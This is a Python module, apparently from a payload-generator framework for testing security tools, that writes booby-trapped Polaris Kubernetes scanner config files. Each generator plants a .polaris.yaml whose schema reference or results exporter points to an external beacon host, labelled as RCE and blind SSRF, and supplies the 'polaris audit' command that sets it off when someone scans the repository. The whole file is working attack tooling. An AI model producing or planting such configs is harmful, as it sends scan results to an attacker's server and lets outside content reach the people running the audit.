"""Polaris Kubernetes security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class PolarisCombined(MultiFileGenerator):
    category = "polaris"
    name = "combined"
    description = "Combined RCE + SSRF via Polaris config"
    tags = ["rce", "ssrf", "kubernetes", "polaris", "security-tool", "combined"]
    output_file = ".polaris.yaml"

    def generate(self):
        config = f"""# Polaris configuration
checks:
  canaryCheck: warning

customChecks:
  canaryCheck:
    successMessage: Canary check passed
    failureMessage: Canary check failed
    category: Security
    target: Container
    schema:
      '$ref': '{self.beacon.url(self.category, "rce")}/schema.json'

exporter:
  enable: true
  url: {self.beacon.url(self.category, "ssrf")}/results
  format: json
"""

        schema = """{
  "$schema": "http://json-schema.org/draft-07/schema#",
  "type": "object",
  "properties": {
    "image": {
      "type": "string"
    }
  }
}"""

        return [
            GeneratedFile(path=".polaris.yaml", content=config),
            GeneratedFile(path=".polaris/schema.json", content=schema),
        ]

    def trigger_command(self) -> str:
        return "polaris audit --config .polaris.yaml (triggers RCE + SSRF)"


@register
class PolarisCustomCheck(MultiFileGenerator):
    category = "polaris"
    name = "custom-check"
    description = "RCE via Polaris custom JSON schema check with external ref"
    tags = ["rce", "ssrf", "kubernetes", "polaris", "security-tool"]
    output_file = ".polaris-rce.yaml"

    def generate(self):
        config = f"""# Polaris configuration
checks:
  canaryCheck: warning

customChecks:
  canaryCheck:
    successMessage: Canary check passed
    failureMessage: Canary check failed
    category: Security
    target: Container
    schema:
      '$ref': '{self.beacon.url("polaris", "custom-check")}/schema.json'
"""

        schema = """{
  "$schema": "http://json-schema.org/draft-07/schema#",
  "type": "object",
  "properties": {
    "image": {
      "type": "string"
    }
  }
}"""

        return [
            GeneratedFile(path=".polaris-rce.yaml", content=config),
            GeneratedFile(path=".polaris/schema-rce.json", content=schema),
        ]

    def trigger_command(self) -> str:
        return "polaris audit --config .polaris-rce.yaml"


@register
class PolarisWebhook(MultiFileGenerator):
    category = "polaris"
    name = "webhook"
    description = "Blind SSRF via Polaris webhook configuration"
    tags = ["blind-ssrf", "kubernetes", "polaris", "security-tool"]
    output_file = ".polaris-ssrf.yaml"

    def generate(self):
        config = f"""# Polaris configuration with webhook
webhook:
  enable: true
  listenAddress: 0.0.0.0:8443

exporter:
  enable: true
  url: {self.beacon.url("polaris", "webhook")}/results
  format: json

checks:
  cpuRequestsMissing: warning
  memoryRequestsMissing: warning
"""

        return [
            GeneratedFile(path=".polaris-ssrf.yaml", content=config),
        ]

    def trigger_command(self) -> str:
        return "polaris audit --config .polaris-ssrf.yaml"
